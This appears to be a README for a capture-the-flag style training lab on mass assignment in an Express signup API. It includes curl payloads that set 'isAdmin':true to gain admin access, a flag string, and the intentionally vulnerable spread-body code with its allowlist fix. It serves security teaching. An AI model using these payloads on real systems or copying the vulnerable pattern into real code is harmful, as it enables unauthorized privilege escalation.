# Mass Assignment — Medium (Incomplete Blocklist)

**Category:** 01-auth (Login/Signup)
**Stack:** Node.js / Express (JSON API)
**Difficulty:** Medium — the reported field is blocked; a sibling field isn't

## Real-World Context

Extremely common real pattern: a team fixes the specific field a report called out, without auditing whether other fields control the same privilege. Apps often accumulate more than one way to express "this user is privileged" over time (`role`, `isAdmin`, `isSuperUser`, `accessLevel`) — a blocklist written in response to one bug report rarely covers all of them.

## Objective

`"role":"admin"` is blocked now — confirm that. Find the other field that also grants access.

Flag: `FLAG{mass_assignment_medium_ok}`

## How to Run

```bash
chmod +x run.sh
./run.sh   # port 8702
```
Visit: `http://localhost:8702/signup`

## Tools to Use

- **Burp Suite Intruder** — put the field NAME itself in the payload position and sweep a small wordlist of common privilege-flag names (`role`, `isAdmin`, `admin`, `is_admin`, `isSuperUser`, `accessLevel`, `permissions`) against the signup endpoint, checking `/admin` after each.
- **curl** — for testing candidates one at a time once you have a shortlist.

## Hints

1. Confirm `role:admin` is rejected — you'll get a normal `user` account.
2. Real apps sometimes have legacy fields left over from before a proper role system existed. What's a common boolean name for "this account has admin rights" that isn't literally `role`?
3. Try `isAdmin` instead of `role`.

## Curl Hints

```bash
# Confirm role is blocked:
curl -X POST http://localhost:8702/api/signup -H "Content-Type: application/json" \
  -d '{"username":"a","password":"x","role":"admin"}'
curl "http://localhost:8702/admin?username=a"   # still forbidden

# Try the sibling field:
curl -X POST http://localhost:8702/api/signup -H "Content-Type: application/json" \
  -d '{"username":"b","password":"x","isAdmin":true}'
curl "http://localhost:8702/admin?username=b"
```

## What's Actually Happening

```js
delete body.role;  // ✅ the reported field is fixed
const newUser = { role: 'user', isAdmin: false, ...body }; // 🚨 isAdmin still passes through
```
Two separate fields both grant admin access in this app's authorization check, but only one was ever identified as sensitive. Real fix: rather than blocklisting individual fields as they're discovered, use an allowlist for what a self-signup request may set — and do a proper audit of every field that authorization logic actually checks, not just the one from the bug report.
